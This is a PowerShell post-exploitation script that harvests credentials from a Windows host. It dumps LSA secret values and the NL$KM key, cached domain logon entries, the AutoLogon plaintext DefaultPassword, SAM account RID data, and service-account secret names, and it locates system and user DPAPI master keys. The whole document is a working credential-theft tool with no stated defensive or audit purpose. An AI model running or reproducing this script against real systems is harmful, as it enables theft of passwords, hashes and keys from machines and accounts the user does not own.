$ErrorActionPreference = "Continue"
Write-Output "=== LSA SECRETS + CREDENTIAL DEEP DIVE ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

# 1. LSA Secrets via direct registry read
Write-Output "`n[LSA_SECRETS]"
try {
    $lsaPath = "HKLM:\SECURITY\Policy\Secrets"
    if (Test-Path $lsaPath) {
        $secrets = Get-ChildItem $lsaPath -ErrorAction Stop
        Write-Output "  Secret count: $($secrets.Count)"
        foreach ($s in $secrets) {
            $name = $s.PSChildName
            Write-Output "  SECRET: $name"
            # Try reading subkeys (CurrVal, OldVal, etc.)
            foreach ($sub in @("CurrVal", "OldVal", "CupdTime", "OupdTime", "SecDesc")) {
                $subPath = "$($s.PSPath)\$sub"
                if (Test-Path $subPath) {
                    try {
                        $val = (Get-ItemProperty $subPath -ErrorAction Stop).'(default)'
                        if ($val -is [byte[]]) {
                            $hex = ($val | Select-Object -First 32 | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                            Write-Output "    $sub = [${($val.Length)}b] $hex..."
                        } else {
                            Write-Output "    $sub = $val"
                        }
                    } catch { Write-Output "    $sub = ERR: $_" }
                }
            }
        }
    } else { Write-Output "  LSA Secrets path NOT accessible" }
} catch { Write-Output "  ERROR: $_" }

# 2. NL$KM key (DPAPI machine key for cached credentials)
Write-Output "`n[NLKM_KEY]"
try {
    $nlkmPath = "HKLM:\SECURITY\Policy\Secrets\NL`$KM\CurrVal"
    if (Test-Path $nlkmPath) {
        $nlkm = (Get-ItemProperty $nlkmPath -ErrorAction Stop).'(default)'
        if ($nlkm -is [byte[]]) {
            $hex = ($nlkm | Select-Object -First 64 | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "  NL`$KM: [${($nlkm.Length)}b] $hex"
        }
    } else { Write-Output "  NL`$KM not found at expected path" }
} catch { Write-Output "  ERROR: $_" }

# 3. Cached domain logons (NL$ entries in SECURITY hive)
Write-Output "`n[CACHED_LOGONS]"
try {
    $cachePath = "HKLM:\SECURITY\Cache"
    if (Test-Path $cachePath) {
        $props = Get-ItemProperty $cachePath -ErrorAction Stop
        $props.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | ForEach-Object {
            $val = $_.Value
            if ($val -is [byte[]]) {
                $hex = ($val | Select-Object -First 32 | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                Write-Output "  $($_.Name): [${($val.Length)}b] $hex..."
            } else {
                Write-Output "  $($_.Name): $val"
            }
        }
    } else { Write-Output "  Cache path not found" }
} catch { Write-Output "  ERROR: $_" }

# 4. DefaultPassword / AutoLogon
Write-Output "`n[AUTOLOGON]"
try {
    $wl = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    $al = Get-ItemProperty $wl -ErrorAction Stop
    Write-Output "  DefaultUserName: $($al.DefaultUserName)"
    Write-Output "  DefaultDomainName: $($al.DefaultDomainName)"
    Write-Output "  DefaultPassword: $($al.DefaultPassword)"
    Write-Output "  AutoAdminLogon: $($al.AutoAdminLogon)"
    Write-Output "  LastUsedUsername: $($al.LastUsedUsername)"
} catch { Write-Output "  ERROR: $_" }

# 5. SAM user RID enumeration + password hints
Write-Output "`n[SAM_USERS_DEEP]"
try {
    $usersPath = "HKLM:\SAM\SAM\Domains\Account\Users"
    if (Test-Path $usersPath) {
        $names = Get-ChildItem "$usersPath\Names" -ErrorAction Stop
        Write-Output "  Users: $($names.Count)"
        foreach ($n in $names) {
            $username = $n.PSChildName
            Write-Output "  USER: $username"
        }
        # Read RID keys
        $ridKeys = Get-ChildItem $usersPath -ErrorAction Stop | Where-Object { $_.PSChildName -match '^\d{8}$' }
        foreach ($rk in $ridKeys) {
            $rid = [int]("0x" + $rk.PSChildName)
            try {
                $vData = (Get-ItemProperty $rk.PSPath -Name "V" -ErrorAction Stop).V
                $fData = (Get-ItemProperty $rk.PSPath -Name "F" -ErrorAction Stop).F
                Write-Output "  RID_$($rk.PSChildName) (=$rid): V=${($vData.Length)}b F=${($fData.Length)}b"
                # F data contains account flags, last logon, password age etc.
                if ($fData.Length -ge 56) {
                    $lastLogon = [BitConverter]::ToInt64($fData, 8)
                    $pwdLastSet = [BitConverter]::ToInt64($fData, 24)
                    $acctFlags = [BitConverter]::ToUInt16($fData, 56)
                    Write-Output "    LastLogon_raw=$lastLogon PwdLastSet_raw=$pwdLastSet Flags=0x$($acctFlags.ToString('X4'))"
                }
            } catch { Write-Output "  RID_$($rk.PSChildName): $_" }
        }
    } else { Write-Output "  SAM users not accessible" }
} catch { Write-Output "  ERROR: $_" }

# 6. SECURITY policy keys
Write-Output "`n[SECURITY_POLICY]"
try {
    $polPath = "HKLM:\SECURITY\Policy"
    if (Test-Path $polPath) {
        Get-ChildItem $polPath -ErrorAction Stop | ForEach-Object {
            $name = $_.PSChildName
            $subCount = (Get-ChildItem $_.PSPath -ErrorAction SilentlyContinue).Count
            Write-Output "  $name (subs=$subCount)"
        }
    }
} catch { Write-Output "  ERROR: $_" }

# 7. Service account passwords (LSA secrets named _SC_*)
Write-Output "`n[SERVICE_PASSWORDS]"
try {
    $lsaPath = "HKLM:\SECURITY\Policy\Secrets"
    if (Test-Path $lsaPath) {
        $svcSecrets = Get-ChildItem $lsaPath -ErrorAction Stop | Where-Object { $_.PSChildName -match "^_SC_" }
        Write-Output "  Service secrets: $($svcSecrets.Count)"
        foreach ($ss in $svcSecrets) {
            Write-Output "  SVC_SECRET: $($ss.PSChildName)"
        }
    }
} catch { Write-Output "  ERROR: $_" }

# 8. DPAPI machine keys
Write-Output "`n[DPAPI_MACHINE]"
try {
    $dpapiSys = Get-ChildItem "C:\Windows\System32\Microsoft\Protect\S-1-5-18\*" -ErrorAction SilentlyContinue
    Write-Output "  System DPAPI keys: $($dpapiSys.Count)"
    foreach ($dk in $dpapiSys | Select-Object -First 5) {
        Write-Output "    $($dk.Name) ($($dk.Length)b)"
    }
    # User DPAPI keys
    $dpapiUsers = Get-ChildItem "C:\Users\*\AppData\Roaming\Microsoft\Protect\*\*" -ErrorAction SilentlyContinue
    Write-Output "  User DPAPI master keys: $($dpapiUsers.Count)"
    foreach ($dk in $dpapiUsers | Select-Object -First 10) {
        $userPath = $dk.FullName -replace '.*\\Users\\([^\\]+)\\.*', '$1'
        Write-Output "    [$userPath] $($dk.Name) ($($dk.Length)b)"
    }
} catch { Write-Output "  ERROR: $_" }

Write-Output "`n=== DONE ==="
